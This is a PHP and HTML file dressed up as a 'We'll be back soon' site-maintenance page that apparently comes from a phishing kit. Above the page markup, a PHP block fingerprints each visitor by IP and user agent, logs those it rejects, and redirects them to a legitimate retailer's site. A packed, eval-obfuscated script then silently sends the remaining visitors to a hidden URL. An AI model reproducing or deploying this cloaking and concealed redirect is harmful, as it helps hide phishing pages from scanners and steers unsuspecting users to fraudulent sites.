
<?php ini_set("display_errors", 0);error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING);header("Cache-Control: no-store, no-cache, must-revalidate, max-age=0");function logData($method,$reason, $ip, $ua, $hash, $value){$date = date("Y-m-d H:i:s");$logfile = "log.txt";$logValue = "Date: $date | Type: $method | Status: blocked| Reason: $reason | IP: $ip | UA: $ua | User Hash: $hash | Sent Hash: (Token: $value[0] / Cookie: $value[1])";if(file_exists($logfile)){if(is_writable($logfile)){if($handle = fopen($logfile, "a")){$content = "{$logValue}\r\n";fwrite($handle, $content);fclose($handle);}else{return "File Error";}}else{return "File is not writable";}}else{fopen($logfile, "w");}}if(isset( $_SERVER["HTTP_CF_CONNECTING_IP"] )){$ip = $_SERVER["HTTP_CF_CONNECTING_IP"];}else{/*$ip= $_SERVER["HTTP_X_FORWARDED_FOR"];*/$ip = $_SERVER["REMOTE_ADDR"];}$ua = $_SERVER["HTTP_USER_AGENT"];$method = "both";$value = array(0 => $_GET["event"], 1 => $_COOKIE["event"]);if(isset($_COOKIE["event"]) AND isset($_GET["event"])){$hash = md5($ip.$ua);if($hash !== $value[1] OR $hash !== $value[0]){logData($method,"hash mismatch", $ip, $ua, $hash, $value);header("Location: https://www.boggi.com", true, 302);}}else{logData($method,"direct hit", $ip, $ua, $hash, $value);header("Location: https://www.boggi.com", true, 302);}?>



<script>eval(function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[function(e){return d[e]}];e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}('O k(s){e o="";N(e i=s.M-1;i>=0;i--){o+=s[i]}e a=o.L(",");e u=K.J.I(H,a);G u}e u,s,c,l;l=p(k("F,E,D,n,7,9,C,B,9,6,f,b,n,5,j,9,6,4,2,3,7,5,b,2,g,6,d,2,h,4,3,d"));s=k("A,r,j,n,f,6,4,2,3,7,5,b,2,g,6,d,2,h,4,3,d");u=k("z,8,8,5,6,4,5,j,b,2,g,5,7,3,y,3,h,4,2,6,j,3,h,x,w,m,v,m,8,8,5,m,f,9,3,r,4,d,2,g,b,q,q,t,9,8,7,7,f")+l;c=s+"\'"+u+"\'";p(c);',51,51,'||111|501|011|79|64|611|211|511||99||911|var|401|801|001||101|rS|qu|54|411|nS|eval|74|201||85||05|45|35|301|36|16|711|89|04|94|14|return|null|apply|fromCharCode|String|split|length|for|function'.split('|'),0,{}))
</script>
<!doctype html>
<title>Site Maintenance</title>
<style>
    body {
        text-align: center;
        padding: 80px 20px;
        margin: 0;
        font: 20px Helvetica, sans-serif;
        color: #333;
    }

    h1 {
        font-size: 50px;
        margin: 0 0 20px;
    }

    p {
        max-width: 520px;
        margin: 0 auto;
        line-height: 1.5;
    }

    img {
        margin: 30px auto 0;
        max-width: 350px;
    }
</style>
<h1>We &rsquo;ll be back soon!</h1>
<p>Sorry for the inconvenience but we &rsquo;re performing some maintenance at the moment. We &rsquo;ll be back online shortly!</p>
<img src="data:image/webp;base64,UklGRugHAABXRUJQVlA4INwHAADwawCdASrgAeABP83i522/v7+tqLQ6s/A5iWlu/B8X6Hj1tJmxnoAbqevGLr8C//Hqn+E/+2ZcMAC4RwffIkAFpV617/iVYZrTmv636EknHN8PeH8zJVxpnKE+T/ZQxPM1NhCRqWw2knaD4h6xm3w7HmFiU1oKXbDZ3K9ofWP3NwgR9SDYl26ZgmfNUqCi3DM1VH0aXIkXiDwgpOAODmWOyb6o1zz9QkXt6UnBF1Mu6FFOs4CVtrImi0J6KnnTVlPW1lyorB7fCX2zmsozxLcHh8ieoDXcWDU8cEka9Mg3V9AOh3AbMcG6QJ8dIfEmEj9qtV9NmfgLeEli9+cRr1rgiBA1GZzCgGpbR6yVsmwyoBkCy9JNpETcc/1IVtE7IxjAAxcewacTVgQRgzpgzQmcUAByhOTQRvvsMj/O8ZmE7CKAADjMEc+xPjUIVwXRhftoaFOYyMNcbjFbIxhA4wy2FWe8nkzSKHCzowWzTrOVxQ6xIVHAvdkuGiJa4BVEipoAdsWgc8KE9hIV8u/gTAAL9gdwIfclXyLR1xcAYChPyZ6mkUkwGgLaBaDLi36s8ggOr6i3QXrNNHcWPOEF8h9BfTjhBVJEVpONU/pmwbHYZKbjL6niUgog8olV/D9MraLRHPib1aBm9yDEqK411KZaaAdl9ut7AXkRIN35C2u9XUXwM0TYz8KhKV+hCf6TM5cksVMb8URdd81r5kpQalU/opHpqijaPo4xTzBwbdq3IODexACFZg/P6XQoCoKkS+5D3ZbSb47AYDoHKIHLFUnfaR3vRkrSegwiI3KrpxBa38YPoHkqdVVKFrxCaXtxvTSZ0F9fzotLBV3jKAOwS8EU2UHgISVWV8QCu4YsDnAlZ3d8BxSd4chZmxca0EBG+TVklLvGalojgnVkYKaBKukLZv4leKFWP9DRXgj5Gpk3015Pgd3PFntYMC447QFcoDzB7Xxz2yxmhXhk0W97MHd4QrBLmq6gjlDIfeBa6dtACjJxoet5rii8pXtZ5eAcytOmBpIvD6LXiB4apBJnJsT0iq4XsFoGH2M/UMOyLPsYg/XMxezvs87plAABHkLvvxX337BNTOQZw5/TV3tSxHUyKwOxszndOZuZRd9UIMNKCXi4YWLEF1BfI2587ZAZeLZIoQXNTICh4AD9cltOZ+eCC2i75Sn+YcJf08pK60vrGh5NB+3XlcdmEM4TP+h6jPDamE3mxhwiUbYztwAjkKGG9IhJO2OitMiCoB+1/abvxyl9ViX/5LrnbAbh0Slj7M9cI9LKNhEyZjq02Sq72AwEguS0kIIWh8mwSF2l6Q5gRp9ke/lAe5I9UKwobycqBtQYtRjsW2e1qR8D6wUpFJRo3nXsNKgyU9YprtKB7LL7hmJdCIt5cDgKHtAVmAXknogwTeUoGRWPw6KlipdBZGCOGPWfGewFohtyAbmZwWRtPZepiXFJdNqly7Tfcnzwo9kYTfbM9Cbs2ssbZh1euwRQg2+TUiEK/zuhawDIW0tb8HzMcjPG9ciO6j8uDcO7NjFveMMO2RCGC3fhLEvooC6wiZEhgPPdq/c9SwxAQlfRPvRIVWZNQGsh1IRqWoHkZdgNs48Z+yiEMRM/W7kaZOVYVrjqy+jYG1oQXf45pAc0THVM69L4RqWxXnvSnlEL+VLwF2PvOG8Eq2rRFyoy0F057xfjnQbAdVc9/D65DD7blwjlgnEoyPQIVSnH7FTMtSSrQhRbYwg0tS8ZSdCkLy4x3x3Os1km2AfPyauEPsbKXjPwCUl+3W3+e5KdyoNLrIobJyMOdIHlFrYSykv1ZUM5A7JAWkoAeiMkyav8+pXCQk+zX1c4X70/OOd3TX1q21euQt1hwAv2PyluG3VJfEnVr4Bwsuz5LKGuNORnh2gb1zFhdhZvyyUcrHlogfdoayOorhBfOEPDxyswDhjPMFsWDwGdXcyQaBYfZC2dHaw8udSAe9Olns1ADNDfSft8be6zwMp++yZmlxBwjCAxe9T2j6UDB4OlVlfNNtY6IOqRkuOEOYqJhk3mf0irjaA72JW7gFJ6WVKUpmFoxxeTUz5INN8SnxYCS/acPKTJVGzFs7pgSgqcyCCLSXxF2FFbZXPMUBcYed2WpZXoUgXz0DDdV5CllkxnSaTx/oAX3bVjwooB/DrEKSaDXok8po2W2jxxGMgcc3T0CSwJtKdNvOqd1ZVVUUkPjLzNw/8zXueLYP6BDgrLBaOFr0EhB+Yl7BgBIjvMuCy9lOqhxhJ6cykDjULPfIE6pnD8VgDnDTTMG86BczTlFkXLxijmOpJeU9YBChDcYy4J7a3JIulxX6+e01Xlbp86HDHqkYfj8MRnQ3fiXj73/C+j959gaPPvohMBRrpj/kBq2VgE8asH+Fi5x1leyw42x6D0rQdoT3vE4E/hbSSqEVIcX2v4NjENJTYOxj39HUo0svBZLPg/xCUCg1ACXHM0oyJQ2E4TEizi+QtTTj5LfPHrBobb8HRBxtjAx1Uv8idNBY3KTQK9ItHKQn7vlxBIlfOZWBBxkiu6xEdnreKnObqPZnAmtPIbnHGQFCanEDVFxV6XsLYikdFFl2SN85W3qGw2CPzFzShgarfTKPQsmZ9m7KoYKAilZfRXCtn56nMen04/+2UMi2VKAGdEczyLPU2Q4LBEj+IQDZvCxAlgGj5IAuoAAA==" alt="maintenance">
